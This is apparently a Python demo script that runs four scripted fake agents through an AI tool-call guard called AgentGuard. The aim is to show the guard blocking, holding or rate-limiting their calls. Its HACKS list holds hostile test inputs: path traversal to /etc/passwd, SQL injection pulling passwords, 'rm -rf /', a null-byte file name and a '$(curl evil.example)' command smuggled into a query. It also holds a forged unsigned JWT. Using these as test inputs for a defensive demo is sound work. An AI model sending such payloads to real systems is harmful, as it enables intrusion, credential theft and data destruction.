"""FAKE demo traffic: four pretend agents with different personalities.

    python -m fake_tools.traffic               (runs until Ctrl+C)
    python -m fake_tools.traffic --minutes 5

They call tools THROUGH AgentGuard nonstop, so the dashboard's Live tab has
something to show. Nothing here is a real AI: each bot is a loop that picks
from a list of calls. AgentGuard cannot tell the difference (it only ever
sees HTTP requests), which is why this is a fair demo of the guard.

  support_bot  well-behaved: looks up orders, searches notes, small refunds.
               Big refunds and note deletions get HELD for a human. Some of
               its replies contain personal data (MASKED), and one note holds
               a prompt injection (reply WITHHELD), through no fault of its own.
  hacker_bot   compromised: path traversal, SQL, shell, null bytes, forged tokens.
  nosy_bot     over-curious: tools it has no rule for, unknown tools, extra arguments.
  flood_bot    buggy retry loop: every few minutes, a burst over the rate limit.

Needs AgentGuard and the two fake tools running (or RUN_FAKE_TOOLS=true in
Docker, see deploy/start.sh). Settings come from the environment:
  AGENTGUARD_URL  default http://127.0.0.1:$PORT (PORT default 8000)
  ADMIN_API_KEY   default: read from .env
"""

import argparse
import os
import random
import secrets
import threading
import time
from collections.abc import Callable
from pathlib import Path
from typing import Any

import httpx

GUARD_URL = os.environ.get("AGENTGUARD_URL", f"http://127.0.0.1:{os.environ.get('PORT', '8000')}").rstrip("/")
RATE_LIMIT = int(os.environ.get("RATE_LIMIT_PER_MINUTE", "60"))  # same setting AgentGuard reads
MAX_PENDING = 4  # do not pile up approvals nobody is looking at

TOOLS = [
    {"name": "lookup_order", "url": "http://127.0.0.1:8001/lookup_order", "kind": "http"},
    {"name": "refund", "url": "http://127.0.0.1:8001/refund", "kind": "http"},
    {"name": "search_notes", "url": "http://127.0.0.1:8002/mcp", "kind": "mcp"},
    {"name": "delete_note", "url": "http://127.0.0.1:8002/mcp", "kind": "mcp"},
]

ORDER_ID = {"type": "string", "pattern": "[A-Z][0-9]{1,9}"}
LOOSE_TEXT = {"type": "string", "max_length": 120}  # a careless rule: the scan must catch attacks

# (tool, effect, arguments) per bot. Deny by default: anything not listed is blocked.
POLICIES: dict[str, list[tuple[str, str, dict]]] = {
    "support_bot": [
        ("lookup_order", "allow", {"order_id": ORDER_ID}),
        ("search_notes", "allow", {"query": {"type": "string", "max_length": 40}}),
        ("refund", "allow", {"order_id": ORDER_ID, "amount": {"type": "integer", "min_value": 1, "max_value": 100}}),
        ("refund", "require_approval", {"order_id": ORDER_ID, "amount": {"type": "integer", "min_value": 101}}),
        ("delete_note", "require_approval", {"note_id": {"type": "string", "pattern": "n[0-9]{1,3}"}}),
    ],
    "hacker_bot": [
        ("lookup_order", "allow", {"order_id": LOOSE_TEXT}),
        ("search_notes", "allow", {"query": LOOSE_TEXT}),
    ],
    "nosy_bot": [("lookup_order", "allow", {"order_id": ORDER_ID})],
    "flood_bot": [("lookup_order", "allow", {"order_id": ORDER_ID})],
}


def read_admin_key() -> str:
    """ADMIN_API_KEY from the environment (Docker, Render), else from .env (laptop)."""
    if os.environ.get("ADMIN_API_KEY"):
        return os.environ["ADMIN_API_KEY"]
    env_file = Path(__file__).resolve().parent.parent / ".env"
    for line in env_file.read_text(encoding="utf-8").splitlines():
        if line.startswith("ADMIN_API_KEY="):
            return line.split("=", 1)[1].strip()
    raise SystemExit("ADMIN_API_KEY is not set")


def log(bot: str, tool: str, arguments: Any, response: httpx.Response) -> None:
    try:
        body = response.json()
        detail = body.get("detail", body.get("status", ""))
    except ValueError:  # not JSON (should not happen, but a log line must never crash a bot)
        detail = ""
    print(f"{time.strftime('%H:%M:%S')}  {bot:<12} {tool:<14} {str(arguments)[:48]:<48} -> {response.status_code} {detail}", flush=True)


class Bot:
    """One fake agent: its own key, its own rules, its own HTTP client."""

    def __init__(self, kind: str, admin: dict[str, str]) -> None:
        self.kind = kind
        self.admin = admin
        self.http = httpx.Client(base_url=GUARD_URL, timeout=15.0)
        self.headers: dict[str, str] = {}
        self.register()

    def register(self) -> None:
        """A fresh agent each run (a key is shown only once, at registration)."""
        name = f"{self.kind}_{secrets.token_hex(2)}"
        key = self.http.post("/agents", json={"name": name}, headers=self.admin).json()["api_key"]
        self.http.post(f"/agents/{name}/activate", headers=self.admin)
        for tool, effect, arguments in POLICIES[self.kind]:
            rule = {"agent": name, "tool": tool, "effect": effect, "arguments": arguments}
            self.http.post("/policies", json=rule, headers=self.admin)
        self.name = name
        self.headers = {"Authorization": f"Bearer {key}"}

    def call(self, tool: str, arguments: dict, headers: dict[str, str] | None = None) -> httpx.Response:
        response = self.http.post("/tool-calls", json={"tool": tool, "arguments": arguments},
                                  headers=headers or self.headers)
        log(self.kind, tool, arguments, response)
        # Daily budget used up (a long demo): start a new "shift" with a fresh agent.
        if response.status_code == 429 and "daily" in response.text:
            self.register()
        return response

    def pending_count(self) -> int:
        return len(self.http.get("/approvals?status=pending", headers=self.admin).json())


# --- What each bot does, one action per loop turn ---


def support_turn(bot: Bot) -> float:
    choice = random.choices(["lookup", "missing", "search", "poisoned", "refund", "big_refund", "delete"],
                            weights=[5, 1, 3, 1, 2, 1, 0.5])[0]
    if choice == "lookup":
        bot.call("lookup_order", {"order_id": random.choice(["A100", "A101", "A102"])})
    elif choice == "missing":
        bot.call("lookup_order", {"order_id": "Z404"})  # the tool says 404
    elif choice == "search":
        bot.call("search_notes", {"query": random.choice(["shipping", "policy", "contact"])})
    elif choice == "poisoned":
        bot.call("search_notes", {"query": "refund"})  # one hit holds a prompt injection
    elif choice == "refund":
        bot.call("refund", {"order_id": random.choice(["A101", "A102"]), "amount": random.randint(10, 100)})
    elif bot.pending_count() < MAX_PENDING:
        if choice == "big_refund":
            bot.call("refund", {"order_id": "A100", "amount": random.choice([150, 240, 499, 900])})
        else:
            bot.call("delete_note", {"note_id": random.choice(["n1", "n2"])})
    return random.uniform(3, 6)


HACKS: list[tuple[str, dict]] = [
    ("lookup_order", {"order_id": "../../etc/passwd"}),
    ("lookup_order", {"order_id": "A1' OR '1'='1"}),
    ("lookup_order", {"order_id": "x; rm -rf /"}),
    ("lookup_order", {"order_id": "report.pdf\x00.exe"}),
    ("search_notes", {"query": "$(curl evil.example)"}),
    ("search_notes", {"query": "x' UNION SELECT password FROM users--"}),
    ("lookup_order", {"order_id": "%2e%2e/%2e%2e/secrets"}),
]
FORGED = {"Authorization": "Bearer eyJhbGciOiJub25lIn0.eyJzdWIiOiJzdXBwb3J0X2JvdCJ9."}  # alg=none, no signature


def hacker_turn(bot: Bot, state: dict) -> float:
    # Forged tokens at most every 40 s: failed logins count per IP, and all
    # bots share one IP; too many would lock out the whole demo for a minute.
    if time.time() - state.get("last_forgery", 0) > 40:
        state["last_forgery"] = time.time()
        bot.call("lookup_order", {"order_id": "A100"}, headers=FORGED)
    else:
        tool, arguments = random.choice(HACKS)
        bot.call(tool, arguments)
    return random.uniform(6, 11)


NOSY: list[tuple[str, dict]] = [
    ("drop_database", {}),                                         # unknown tool
    ("send_email", {"to": "everyone@example.com"}),                # not registered
    ("refund", {"order_id": "A100", "amount": 5}),                 # no rule for this bot
    ("delete_note", {"note_id": "n2"}),                            # no rule for this bot
    ("lookup_order", {"order_id": "A100", "include_all": True}),   # argument not in its rule
    ("lookup_order", {"order_id": "*"}),                           # outside the allowed pattern
]


def nosy_turn(bot: Bot) -> float:
    tool, arguments = random.choice(NOSY)
    bot.call(tool, arguments)
    return random.uniform(8, 14)


def flood_turn(bot: Bot) -> float:
    for _ in range(RATE_LIMIT + 8):  # a retry loop gone wrong: just over the limit
        bot.call("lookup_order", {"order_id": "A101"})
    return random.uniform(150, 240)


def run_bot(turn: Callable[[], float], stop: threading.Event, first_delay: float) -> None:
    stop.wait(first_delay)
    while not stop.is_set():
        try:
            pause = turn()
        except httpx.HTTPError as error:  # AgentGuard restarting, network hiccup: keep going
            print(f"(connection problem: {error}; retrying)", flush=True)
            pause = 5
        stop.wait(pause)


def wait_for_guard() -> None:
    for _ in range(120):
        try:
            if httpx.get(f"{GUARD_URL}/health", timeout=3).status_code == 200:
                return
        except httpx.HTTPError:
            pass
        time.sleep(1)
    raise SystemExit(f"AgentGuard did not answer at {GUARD_URL}")


def main() -> None:
    parser = argparse.ArgumentParser(description="Fake agents calling tools through AgentGuard.")
    parser.add_argument("--minutes", type=float, default=0, help="stop after this long (0 = until Ctrl+C)")
    args = parser.parse_args()

    wait_for_guard()
    admin = {"Authorization": f"Bearer {read_admin_key()}"}
    with httpx.Client(base_url=GUARD_URL, timeout=15.0) as http:
        for tool in TOOLS:
            http.post("/tools", json=tool, headers=admin)  # 409 = already registered: fine
            http.post(f"/tools/{tool['name']}/activate", headers=admin)

    support, hacker, nosy, flood = (Bot(kind, admin) for kind in ("support_bot", "hacker_bot", "nosy_bot", "flood_bot"))
    hacker_state: dict = {}
    stop = threading.Event()
    threads = [
        threading.Thread(target=run_bot, args=(lambda: support_turn(support), stop, 0), daemon=True),
        threading.Thread(target=run_bot, args=(lambda: hacker_turn(hacker, hacker_state), stop, 2), daemon=True),
        threading.Thread(target=run_bot, args=(lambda: nosy_turn(nosy), stop, 4), daemon=True),
        threading.Thread(target=run_bot, args=(lambda: flood_turn(flood), stop, 20), daemon=True),
    ]
    for thread in threads:
        thread.start()
    print(f"Demo traffic running against {GUARD_URL}. Ctrl+C to stop.", flush=True)
    deadline = time.time() + args.minutes * 60 if args.minutes else float("inf")
    try:
        # Short waits in a loop: on Windows one long wait() ignores Ctrl+C.
        while time.time() < deadline:
            time.sleep(0.5)
    except KeyboardInterrupt:
        pass
    stop.set()


if __name__ == "__main__":
    main()
